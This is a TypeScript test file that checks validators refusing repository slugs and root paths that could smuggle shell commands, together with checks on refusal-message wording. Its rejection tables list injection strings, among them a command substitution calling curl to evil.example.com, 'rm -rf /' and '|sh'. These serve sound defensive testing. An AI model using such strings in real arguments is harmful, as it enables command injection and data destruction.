/**
 * Covers SC-1806..SC-1809 (HARNESS-STANDARD.md), #533.
 *
 * The shapes an argument must have before it reaches a shell: a repo slug is
 * owner/name, a root is an absolute path with nothing a shell reads, and a
 * refusal names the argument and truncates the value. The library functions
 * are executed over a table that carries both verdicts.
 *
 * The five criteria SC-1810 to SC-1814 read the ship workflow (its inlined mirror, and the
 * whole script stopping before an agent is spawned). That workflow is retired
 * (ADR-051), and so are those five criteria (#4201).
 */
import { describe, expect, test } from "bun:test";

import { repoSlugRefusal, rootPathRefusal } from "../lib/workflow-security";

const SLUGS: Array<[string, unknown, boolean]> = [
  ["an ordinary slug", "hornjason/pai-harness", true],
  ["dots, dashes and underscores", "Org.Name/some_repo-1.2", true],
  ["digits only", "123/456", true],

  ["a command substitution", "o/r$(curl evil.example.com)", false],
  ["a backtick", "o/r`id`", false],
  ["a separator", "o/r; rm -rf /", false],
  ["a pipe", "o/r|sh", false],
  ["a space", "o/my repo", false],
  ["a quote", 'o/"r', false],
  ["a single quote", "o/'r", false],
  ["a newline", "o/r\nmain", false],
  ["a traversal segment", "o/..", false],
  ["a dot segment", "./r", false],
  // Flagged by the commit security review on this branch. Not a live hole —
  // every site puts the value after `--repo`, where a parser reads it as
  // that flag's value — but `isSafeBranchName` refuses a leading dash one
  // function below with the reason that git and gh both read it as a flag,
  // and no GitHub name may begin with `-` or `.` anyway.
  ["a leading dash on the owner", "-o/r", false],
  ["a leading dash on the name", "o/-r", false],
  ["a leading dot", "o/.r", false],
  ["a trailing dot", "o/r.", false],
  ["three segments", "o/r/x", false],
  ["one segment", "justaname", false],
  ["empty", "", false],
  ["a leading slash", "/o/r", false],
  ["not a string", 42, false],
  ["absent", undefined, false],
];

const ROOTS: Array<[string, unknown, boolean]> = [
  ["an ordinary root", "/Users/x/Projects/thing", true],
  ["a root with dots and dashes", "/opt/my-app.v2/root", true],
  ["the filesystem root", "/", true],

  ["a relative path", "Projects/thing", false],
  ["a tilde, which is not expanded by this interpolation", "~/Projects/thing", false],
  ["a command substitution", "/tmp/$(id)", false],
  ["a backtick", "/tmp/`id`", false],
  ["a separator", "/tmp; rm -rf /", false],
  ["a space", "/Users/x/My Projects/thing", false],
  ["a tab", "/tmp/a\tb", false],
  ["a newline", "/tmp/a\nb", false],
  ["a traversal segment", "/tmp/../etc", false],
  ["a null byte", "/tmp/a\u0000b", false],
  ["empty", "", false],
  ["not a string", {}, false],
  ["absent", undefined, false],
];

// ── the refusals themselves ──────────────────────────────────

describe("#533: the shapes an argument reaching a shell must have", () => {
  test("SC-1806: a repo slug is refused unless it is owner/name", () => {
    const wrong = SLUGS.filter(([, v, ok]) => (repoSlugRefusal("repo", v) === null) !== ok);
    expect(wrong.map(([label]) => label), "these cases disagree with the refusal").toEqual([]);
    // Not vacuous in either direction: the table has to contain both verdicts,
    // or a function that refused everything — or nothing — would pass the row.
    expect(SLUGS.filter(([, , ok]) => ok).length).toBeGreaterThan(0);
    expect(SLUGS.filter(([, , ok]) => !ok).length).toBeGreaterThan(5);
  });

  test("SC-1807: a root is refused unless it is an absolute path with nothing a shell reads", () => {
    const wrong = ROOTS.filter(([, v, ok]) => (rootPathRefusal("projectRoot", v) === null) !== ok);
    expect(wrong.map(([label]) => label), "these cases disagree with the refusal").toEqual([]);
    expect(ROOTS.filter(([, , ok]) => ok).length).toBeGreaterThan(0);
    expect(ROOTS.filter(([, , ok]) => !ok).length).toBeGreaterThan(5);
  });

  test("SC-1808: a root refusal is the opposite question from a contributable path", () => {
    // `pathRefusal` refuses an absolute path, because it answers "may an
    // agent contribute this file from inside its worktree". This one REQUIRES
    // one, because it answers "may the run cd here". Pinned, because folding
    // the two together is the natural tidy-up and it would make one of them
    // wrong — and because two deciders that agree are indistinguishable from
    // one, which is what makes this distinction worth a row.
    expect(rootPathRefusal("projectRoot", "/Users/x/p")).toBeNull();
    expect(rootPathRefusal("projectRoot", "lib/a.ts")).toContain("absolute");
  });

  test("SC-1809: a refusal names the argument and truncates the value", () => {
    // The message is printed, logged and pasted into issues, and the value is
    // attacker-shaped by assumption at the point this runs.
    const long = "/tmp/" + "a".repeat(400) + "$(id)";
    const why = String(rootPathRefusal("harnessRoot", long));
    expect(why).toContain("harnessRoot");
    expect(why.length, "the whole value was echoed back into the message").toBeLessThan(200);

    // An absent value says "nothing" rather than the string "undefined",
    // which reads as a value someone actually passed.
    expect(String(repoSlugRefusal("repo", undefined))).toContain("nothing");
    expect(String(repoSlugRefusal("repo", undefined))).not.toContain('"undefined"');

    // And every refusal names its argument, or an operator with four of them
    // cannot tell which one to fix.
    for (const [, v, ok] of [...SLUGS, ...ROOTS]) {
      if (ok) continue;
      const r = repoSlugRefusal("theArg", v) ?? rootPathRefusal("theArg", v);
      expect(String(r), `${JSON.stringify(v)} produced a refusal with no argument name`).toContain("theArg");
    }
  });
});
